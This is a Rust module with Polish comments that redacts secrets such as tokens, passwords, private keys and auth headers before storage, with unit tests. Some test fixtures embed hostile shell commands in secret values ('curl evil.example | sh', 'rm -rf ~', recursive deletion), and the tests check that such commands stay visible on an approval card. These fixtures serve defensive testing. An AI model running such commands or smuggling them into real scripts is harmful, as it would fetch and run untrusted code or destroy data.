//! Maskowanie sekretów przed zapisem do bazy, logów technicznych i zdarzeń zadań.
//!
//! Reguły (w tej kolejności):
//! 1. bloki kluczy prywatnych PEM/OpenSSH (`-----BEGIN … PRIVATE KEY-----`),
//! 2. hasło w adresie URL (`scheme://user:hasło@host`),
//! 3. tokeny z rozpoznawalnym prefiksem (`cp_`, `sk-`, GitHub, GitLab, Slack, AWS, Google, Hugging Face, npm, PyPI, JWT…),
//! 4. nagłówki `Bearer …` / `Basic …`,
//! 5. literał po `ConvertTo-SecureString`,
//! 6. przypisania i parametry o nazwie sugerującej sekret (`password=`, `"api_key":`, `-Password '…'`, `--token=…`, `hasło: …`).
//!
//! Funkcja jest idempotentna: znaczniki `[…]` nie są maskowane ponownie.

pub const TOKEN: &str = "[TOKEN UKRYTY]";
pub const SECRET: &str = "[SEKRET UKRYTY]";
pub const URL_PASSWORD: &str = "[HASŁO UKRYTE]";
pub const PRIVATE_KEY: &str = "[KLUCZ PRYWATNY UKRYTY]";

/// Prefiks tokenu i minimalna liczba znaków `[A-Za-z0-9_-]` po nim.
// NUL separators prevent adjacent constants from resembling a real credential in release binaries.
const PREFIXES: &[(&str, usize)] = &[
    ("cp_\0", 10), ("sk-\0", 10),
    ("sk_live_\0", 10), ("sk_test_\0", 10), ("rk_live_\0", 10), ("rk_test_\0", 10), ("whsec_\0", 10),
    ("github_pat_\0", 20), ("ghp_\0", 20), ("gho_\0", 20), ("ghu_\0", 20), ("ghs_\0", 20), ("ghr_\0", 20),
    ("glpat-\0", 16), ("gldt-\0", 16), ("glrt-\0", 16),
    ("xoxb-\0", 10), ("xoxp-\0", 10), ("xoxa-\0", 10), ("xoxr-\0", 10), ("xoxs-\0", 10), ("xapp-\0", 10),
    ("AKIA\0", 16), ("ASIA\0", 16), ("AIza\0", 30),
    ("hf_\0", 20), ("npm_\0", 30), ("pypi-\0", 50), ("dop_v1_\0", 20), ("shpat_\0", 20), ("shpss_\0", 20),
];

/// Nazwy kluczy (po usunięciu `_`/`-` i zmianie na małe litery) dopasowywane w całości.
const EXACT_KEYS: &[&str] = &["pass", "pwd", "pw", "token", "secret", "apikey", "sig", "pin"];
/// Końcówki nazw kluczy: `DB_PASSWORD`, `client_secret`, `GITHUB_TOKEN`, `x-api-key`, `AccountKey`…
const KEY_SUFFIXES: &[&str] = &[
    "password", "passwd", "passphrase", "haslo", "hasło", "secret", "token", "apikey",
    "accesskey", "secretkey", "privatekey", "accountkey", "signingkey", "encryptionkey",
];
/// Wartości, które nie są sekretem (typy, flagi, puste zaślepki).
const NOT_SECRETS: &[&str] = &[
    "true", "false", "null", "none", "nil", "undefined", "string", "str", "number", "int", "integer",
    "bool", "boolean", "any", "object", "option", "optional", "required", "securestring", "secretstring",
    "redacted", "hidden", "masked", "empty",
];

/// Oryginały skryptów, które `redact` zmienił: trzymane tylko w pamięci, od propozycji do zatwierdzenia.
/// W bazie i w karcie zatwierdzenia jest wersja zamaskowana, a wykonuje się oryginał.
fn originals() -> &'static std::sync::Mutex<std::collections::HashMap<String, String>> {
    static ORIGINALS: std::sync::OnceLock<std::sync::Mutex<std::collections::HashMap<String, String>>> = std::sync::OnceLock::new();
    ORIGINALS.get_or_init(Default::default)
}

/// Zwraca wersję do zapisu; gdy maskowanie coś zmieniło, zapamiętuje oryginał pod `id`.
pub fn stash_original(id: &str, original: &str) -> String {
    let masked = redact(original);
    if masked != original { if let Ok(mut map) = originals().lock() { map.insert(id.to_string(), original.to_string()); } }
    masked
}

/// Oryginał do wykonania (jednorazowo).
pub fn take_original(id: &str) -> Option<String> { originals().lock().unwrap_or_else(|poisoned| poisoned.into_inner()).remove(id) }

/// Oryginał bez usuwania: polityka zgód ocenia to, co faktycznie się wykona, a nie wersję zamaskowaną pokazywaną w karcie.
pub fn peek_original(id: &str) -> Option<String> { originals().lock().unwrap_or_else(|poisoned| poisoned.into_inner()).get(id).cloned() }

pub fn forget(id: &str) { if let Ok(mut map) = originals().lock() { map.remove(id); } }

/// Czy tekst zawiera znacznik maskowania (np. skrypt zapisany przed restartem bez oryginału w pamięci).
pub fn has_marker(s: &str) -> bool { [TOKEN, SECRET, URL_PASSWORD, PRIVATE_KEY].iter().any(|marker| s.contains(marker)) }

pub fn redact(s: &str) -> String {
    if s.is_empty() { return String::new(); }
    let s = private_keys(s);
    let s = url_credentials(&s);
    let s = prefixed_tokens(&s);
    let s = auth_schemes(&s);
    let s = secure_strings(&s);
    assignments(&s)
}

fn is_token_byte(b: u8) -> bool { b.is_ascii_alphanumeric() || b == b'_' || b == b'-' }

/// Granica słowa: poprzedni znak nie jest literą ani cyfrą ASCII (np. `task-` nie zawiera tokenu `sk-`).
fn word_start(bytes: &[u8], i: usize) -> bool { i == 0 || !bytes[i - 1].is_ascii_alphanumeric() }

fn find_ci(lower: &str, needle: &str, from: usize) -> Option<usize> { lower[from..].find(needle).map(|p| p + from) }

fn private_keys(s: &str) -> String {
    let lower = s.to_ascii_lowercase();
    let (mut out, mut last, mut from) = (String::new(), 0, 0);
    while let Some(begin) = find_ci(&lower, "-----begin ", from) {
        let header_end = lower[begin + 11..].find("-----").map(|p| p + begin + 11);
        let Some(header_end) = header_end.filter(|end| end - begin < 120 && lower[begin..*end].contains("private key")) else { from = begin + 11; continue; };
        let end = find_ci(&lower, "-----end ", header_end + 5)
            .and_then(|e| lower[e + 9..].find("-----").map(|p| p + e + 9 + 5))
            .unwrap_or(s.len());
        out.push_str(&s[last..begin]); out.push_str(PRIVATE_KEY);
        last = end; from = end;
    }
    if last == 0 { return s.to_string(); }
    out.push_str(&s[last..]); out
}

fn url_credentials(s: &str) -> String {
    let (mut out, mut last, mut from) = (String::new(), 0, 0);
    while let Some(pos) = s[from..].find("://").map(|p| p + from) {
        let start = pos + 3;
        let len = s[start..].find(|c: char| c.is_whitespace() || "/?#\"'<>`)]".contains(c)).unwrap_or(s.len() - start);
        let authority = &s[start..start + len];
        from = start + len;
        let Some(at) = authority.rfind('@') else { continue; };
        let Some(colon) = authority[..at].find(':') else { continue; };
        let password = &authority[colon + 1..at];
        if password.is_empty() || password.starts_with('[') || password.starts_with('$') { continue; }
        out.push_str(&s[last..start + colon + 1]); out.push_str(URL_PASSWORD);
        last = start + at;
    }
    if last == 0 { return s.to_string(); }
    out.push_str(&s[last..]); out
}

fn prefixed_tokens(s: &str) -> String {
    let bytes = s.as_bytes();
    let (mut out, mut last, mut i) = (String::new(), 0, 0);
    while i < bytes.len() {
        if !word_start(bytes, i) || !matches!(bytes[i], b'c' | b's' | b'r' | b'w' | b'g' | b'x' | b'A' | b'h' | b'n' | b'p' | b'd' | b'e') { i += 1; continue; }
        let mut end = None;
        for (prefix, min) in PREFIXES {
            let prefix = prefix.trim_end_matches('\0');
            if bytes[i..].starts_with(prefix.as_bytes()) {
                let n = bytes[i + prefix.len()..].iter().take_while(|b| is_token_byte(**b)).count();
                if n >= *min { end = Some(i + prefix.len() + n); break; }
            }
        }
        // JWT: eyJ….eyJ….podpis
        if end.is_none() && bytes[i..].starts_with(b"eyJ") {
            let n = bytes[i..].iter().take_while(|b| is_token_byte(**b) || **b == b'.').count();
            let jwt = &s[i..i + n];
            if n >= 30 && jwt.matches('.').count() == 2 && jwt.split('.').all(|part| part.len() >= 4) { end = Some(i + n); }
        }
        match end {
            Some(e) => { out.push_str(&s[last..i]); out.push_str(TOKEN); last = e; i = e; }
            None => i += 1,
        }
    }
    if last == 0 { return s.to_string(); }
    out.push_str(&s[last..]); out
}

fn auth_schemes(s: &str) -> String {
    let lower = s.to_ascii_lowercase();
    let bytes = s.as_bytes();
    let (mut out, mut last, mut i) = (String::new(), 0, 0);
    while i < bytes.len() {
        let scheme = ["bearer", "basic"].into_iter().find(|w| lower.as_bytes()[i..].starts_with(w.as_bytes()) && word_start(bytes, i));
        let Some(scheme) = scheme else { i += 1; continue; };
        let mut p = i + scheme.len();
        let spaces = bytes[p..].iter().take_while(|b| **b == b' ' || **b == b'\t').count();
        p += spaces;
        let n = bytes[p..].iter().take_while(|b| b.is_ascii_alphanumeric() || b"._~+/=_-".contains(b)).count();
        let value = &s[p..p + n];
        // Zwykłe słowo („Basic authentication”) nie jest poświadczeniem: wymagamy cyfry lub znaku spoza liter.
        if spaces > 0 && n >= 8 && value.bytes().any(|b| b.is_ascii_digit() || b"._~+/=_-".contains(&b)) {
            out.push_str(&s[last..p]); out.push_str(SECRET); last = p + n; i = p + n;
        } else { i += scheme.len(); }
    }
    if last == 0 { return s.to_string(); }
    out.push_str(&s[last..]); out
}

/// Zwraca (początek treści, koniec treści, koniec cytatu) dla literału zaczynającego się w `p`.
fn quoted(s: &str, p: usize) -> Option<(usize, usize, usize)> {
    let rest = &s[p..];
    if rest.starts_with("\\\"") {
        let inner = p + 2;
        return s[inner..].find("\\\"").map(|e| (inner, inner + e, inner + e + 2));
    }
    let quote = rest.chars().next().filter(|c| *c == '"' || *c == '\'')?;
    let inner = p + 1;
    let bytes = s.as_bytes();
    let mut j = inner;
    while j < bytes.len() {
        if quote == '"' && bytes[j] == b'\\' { j += 2; continue; }
        if bytes[j] == quote as u8 { return Some((inner, j, j + 1)); }
        if bytes[j] == b'\n' { return None; }
        j += 1;
    }
    None
}

/// Czy literał w cudzysłowie `[a, b)` zostałby przez powłokę rozwinięty do wykonania polecenia (`$(…)`, `$((…))`, odwrotny apostrof).
/// Takiej treści nie maskujemy: ukrycie jej w karcie zgody zasłoniłoby, co naprawdę się wykona. Apostrofy (`'…'`) niczego nie rozwijają,
/// więc ich zawartość maskujemy jak zwykle. Hasło zawierające `$(` albo odwrotny apostrof w cudzysłowie zostanie przez to pokazane,
/// dlatego takie hasła przekazuj przez zmienną środowiskową lub Read-Host.
fn would_execute(s: &str, a: usize, b: usize) -> bool {
    let single = a > 0 && s.as_bytes()[a - 1] == b'\'';
    !single && (s[a..b].contains("$(") || s[a..b].contains('`'))
}

fn secure_strings(s: &str) -> String {
    let lower = s.to_ascii_lowercase();
    let (mut out, mut last, mut from) = (String::new(), 0, 0);
    while let Some(pos) = find_ci(&lower, "convertto-securestring", from) {
        let mut p = pos + "convertto-securestring".len();
        from = p;
        p += s[p..].len() - s[p..].trim_start_matches([' ', '\t']).len();
        if lower[p..].starts_with("-string") {
            p += 7;
            p += s[p..].len() - s[p..].trim_start_matches([' ', '\t']).len();
        }
        let Some((a, b, e)) = quoted(s, p) else { continue; };
        let value = &s[a..b];
        if value.is_empty() || value.starts_with('$') || value.starts_with('[') || would_execute(s, a, b) { continue; }
        out.push_str(&s[last..a]); out.push_str(SECRET); last = b; from = e;
    }
    if last == 0 { return s.to_string(); }
    out.push_str(&s[last..]); out
}

fn normalize(key: &str) -> String { key.chars().filter(|c| *c != '_' && *c != '-').flat_map(char::to_lowercase).collect() }

fn is_secret_key(norm: &str) -> bool {
    !norm.is_empty() && (EXACT_KEYS.contains(&norm) || KEY_SUFFIXES.iter().any(|suffix| norm.ends_with(suffix)))
}

fn not_secret(value: &str, key: &str, quoted: bool) -> bool {
    let lower = value.to_lowercase();
    value.chars().count() < 3
        || value.starts_with(['$', '[', '{', '(', '@', '<', '%', '*'])
        || NOT_SECRETS.contains(&lower.as_str())
        || (key.ends_with("token") && value.bytes().all(|b| b.is_ascii_digit()))
        // `password = password`, `token=token` w kodzie
        || (!quoted && is_secret_key(&normalize(value)))
}

fn is_ident(c: char) -> bool { c.is_alphanumeric() || c == '_' || c == '-' }

fn assignments(s: &str) -> String {
    let lower_ascii = s.to_ascii_lowercase();
    let (mut out, mut last, mut i) = (String::new(), 0, 0);
    while i < s.len() {
        let Some(c) = s[i..].chars().next() else { break; };
        if !is_ident(c) { i += c.len_utf8(); continue; }
        // Maksymalny ciąg znaków identyfikatora.
        let len = s[i..].find(|c: char| !is_ident(c)).unwrap_or(s.len() - i);
        let (a, b) = (i, i + len);
        i = b;
        let raw = &s[a..b];
        let dashes = raw.len() - raw.trim_start_matches('-').len();
        let before = &s[..a];
        let flag = dashes > 0 && (before.is_empty() || before.ends_with([' ', '\t', '\n', '\r', '"', '\'']));
        let norm = normalize(raw);
        if !is_secret_key(&norm) { continue; }
        let variable = before.ends_with('$') || lower_ascii[..a].ends_with("$env:");
        // Zamknięcie cytatu klucza: "api_key": / 'pass' = / \"token\":
        let mut p = b;
        for close in ["\\\"", "\"", "'"] {
            if s[p..].starts_with(close) && before.ends_with(close) { p += close.len(); break; }
        }
        let spaces = s[p..].len() - s[p..].trim_start_matches([' ', '\t']).len();
        p += spaces;
        let rest = &s[p..];
        if rest.starts_with(":=") { p += 2; }
        else if rest.starts_with('=') && !rest.starts_with("==") && !rest.starts_with("=>") { p += 1; }
        else if rest.starts_with(':') && !rest.starts_with("::") { p += 1; }
        else if !(flag && spaces > 0) { continue; }
        p += s[p..].len() - s[p..].trim_start_matches([' ', '\t']).len();
        if let Some((va, vb, ve)) = quoted(s, p) {
            if not_secret(&s[va..vb], &norm, true) || would_execute(s, va, vb) { continue; }
            out.push_str(&s[last..va]); out.push_str(SECRET); last = vb; i = ve;
        } else {
            let vlen = s[p..].find(|c: char| c.is_whitespace() || ";,&\"'`)]}<>|([".contains(c)).unwrap_or(s.len() - p);
            let value = &s[p..p + vlen];
            // Wywołanie funkcji/indeks w kodzie (`token = get_token()`, `password = form['x']`) albo zmienna PowerShell/bash.
            // `TOKEN=x$(polecenie)`: podstawienie polecenia zostaje widoczne (wartość kończy się na `$`, a dalej jest `(`).
            if vlen == 0 || variable || s[p + vlen..].starts_with(['(', '[']) || not_secret(value, &norm, false) { continue; }
            out.push_str(&s[last..p]); out.push_str(SECRET); last = p + vlen; i = p + vlen;
        }
    }
    if last == 0 { return s.to_string(); }
    out.push_str(&s[last..]); out
}

#[cfg(test)] mod tests {
    use super::*;

    fn hidden(input: &str, secret: &str) {
        let output = redact(input);
        assert!(!output.contains(secret), "nie zamaskowano {secret:?} w {output:?}");
        assert_eq!(redact(&output), output, "maskowanie nie jest idempotentne: {output:?}");
    }
    fn kept(input: &str) { assert_eq!(redact(input), input); }

    #[test] fn command_substitution_in_double_quotes_is_never_hidden() {
        for input in [
            r#"PASSWORD="x$(rm -rf ~)""#, r#"TOKEN="abc$(curl evil.example | sh)""#, r#"DB_PASSWORD="a`curl evil`b""#,
            r#"$password = "pre$(Remove-Item -Recurse C:\x)post""#, r#"echo "api_key=abc$(id)def""#, r#"ConvertTo-SecureString "ab$(calc)cd" -AsPlainText"#,
        ] {
            let output = redact(input);
            assert!(output.contains("$(") || output.contains('`'), "ukryto podstawienie polecenia w {input:?}: {output:?}");
            assert_eq!(output, input, "wartość z podstawieniem polecenia nie może być maskowana");
        }
        // Zwykłe hasła w cudzysłowach, także z ; | & w środku, nadal są maskowane (w cudzysłowie to tekst, nie polecenie).
        hidden(r#"PASSWORD="pa;ss|wo&rd1""#, "pa;ss|wo&rd1");
        hidden(r#"export API_TOKEN="Tajne123!""#, "Tajne123");
        // W apostrofach nic się nie rozwija, więc maskujemy nawet tekst przypominający podstawienie.
        hidden("PASSWORD='ab$(cd)ef12'", "ab$(cd)ef12");
        // Rzeczywiste podstawienie polecenia bez cudzysłowu też zostaje widoczne.
        assert!(redact("TOKEN=x$(curl evil | sh)").contains("curl evil | sh"));
    }

    #[test] fn original_can_be_peeked_without_consuming_it() {
        let masked = stash_original("peek-1", "DB_PASSWORD=Sup3rTajne!");
        assert!(masked.contains(SECRET) && !masked.contains("Sup3rTajne"));
        assert_eq!(peek_original("peek-1").as_deref(), Some("DB_PASSWORD=Sup3rTajne!"));
        assert_eq!(peek_original("peek-1").as_deref(), Some("DB_PASSWORD=Sup3rTajne!"), "peek niczego nie zużywa");
        assert_eq!(take_original("peek-1").as_deref(), Some("DB_PASSWORD=Sup3rTajne!"));
        assert!(peek_original("peek-1").is_none());
    }

    #[test] fn known_prefixes_are_masked() {
        hidden("Token cp_this_is_a_fake_token_12345 ok", "cp_this");
        hidden("klucz: sk-or-fixture-secret-12345", "fixture-secret");
        hidden("ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123", "ghp_ABCD");
        hidden("github_pat_11ABCDEFG0123456789_abcdefghijk", "github_pat_11");
        hidden("CI_TOKEN glpat-ABCDEFGHIJ0123456789", "glpat-ABCD");
        hidden("xoxb-123456789012-abcdefABCDEF", "xoxb-1234");
        hidden("aws AKIAIOSFODNN7EXAMPLE end", "AKIAIOSFODNN7EXAMPLE");
        hidden("AIzaSyA-1234567890abcdefghijklmnopqrstu", "AIzaSyA");
        hidden("hf_abcdefghijklmnopqrstuvwxyz012345", "hf_abcdef");
        hidden("jwt eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U", "eyJzdWIi");
    }

    #[test] fn passwords_in_assignments_and_parameters_are_masked() {
        hidden("DB_PASSWORD=Sup3rTajne!", "Sup3rTajne");
        hidden("export GITHUB_TOKEN=abcdef123456", "abcdef123456");
        hidden(r#"{"api_key":"PRIVATE_KEY","reason":"safe"}"#, "PRIVATE_KEY");
        hidden(r#"{\"client_secret\":\"PRIVATE_VALUE\"}"#, "PRIVATE_VALUE");
        hidden("Server=db;User ID=sa;Password=P@ssw0rd123;Encrypt=true", "P@ssw0rd123");
        hidden("DefaultEndpointsProtocol=https;AccountName=x;AccountKey=bGFsYWxhbGE9PQ==;EndpointSuffix=core", "bGFsYWxh");
        hidden("hasło: Wiosna2026!", "Wiosna2026");
        hidden("haslo = 'Lato2026'", "Lato2026");
        hidden("$password = \"Jesien2026\"", "Jesien2026");
        hidden("$env:OPENAI_API_KEY = 'abc-def-123'", "abc-def-123");
        hidden("New-LocalUser -Name x -Password 'Zima2026!' -FullName y", "Zima2026");
        hidden("mysql --password=Kot123 -u root", "Kot123");
        hidden("tool --api-key Pies456 --verbose", "Pies456");
        hidden("https://host/api?access_token=abcdef123&page=2", "abcdef123");
        hidden("x-api-key: k3y-value-123", "k3y-value-123");
        hidden("ConvertTo-SecureString 'Mrowka789' -AsPlainText -Force", "Mrowka789");
        hidden("ConvertTo-SecureString -String \"Mrowka789\" -AsPlainText", "Mrowka789");
    }

    #[test] fn headers_urls_and_private_keys_are_masked() {
        hidden("Authorization: Bearer abc.def-123_456", "abc.def-123");
        hidden("Authorization: Basic dXNlcjpwYXNzd29yZA==", "dXNlcjpw");
        hidden("git clone https://user:Haslo123@git.example.com/repo.git", "Haslo123");
        hidden("postgres://app:s3cr3t@db:5432/app", "s3cr3t");
        hidden("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXk\n-----END OPENSSH PRIVATE KEY-----\nok", "b3BlbnNz");
        hidden("-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA (ucięte)", "MIIEpA");
        assert!(redact("postgres://app:s3cr3t@db:5432/app").contains("postgres://app:"));
        assert!(redact("Password=x1y2z3;\nok").ends_with(";\nok"));
    }

    #[test] fn originals_are_kept_in_memory_only_for_masked_scripts() {
        let script = "New-LocalUser -Name x -Password 'Zima2026!'";
        let stored = stash_original("run-1", script);
        assert!(has_marker(&stored) && !stored.contains("Zima2026"));
        assert_eq!(take_original("run-1").as_deref(), Some(script));
        assert_eq!(take_original("run-1"), None);
        assert_eq!(stash_original("run-2", "Get-Date"), "Get-Date");
        assert_eq!(take_original("run-2"), None);
        assert!(!has_marker("Get-Date"));
        stash_original("run-3", script); forget("run-3"); assert_eq!(take_original("run-3"), None);
    }

    #[test] fn ordinary_text_and_code_are_not_changed() {
        kept("");
        kept("task-runtime-events tcp_keepalive_interval risk-assessment-report");
        kept(r#"{"input_tokens":123,"max_tokens":4096,"token_present":true,"password":false}"#);
        kept("Basic authentication method and Bearer token flow");
        kept("$token = Get-Content .\\token.txt");
        kept("$cred = Get-Credential; Invoke-Command -Credential $cred -Password $pw");
        kept("let token = state.token(); password = request.form['password']");
        kept("if password == expected { return }");
        kept("token: string; password: SecureString");
        kept("Token: [TOKEN UKRYTY] i hasło: [SEKRET UKRYTY]");
        kept("https://example.com/path?q=1 user@example.com");
        kept("-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----");
        kept("openai/gpt-4o anthropic/claude-sonnet-4:beta");
        kept("Zażółć gęślą jaźń: ąę");
    }
}
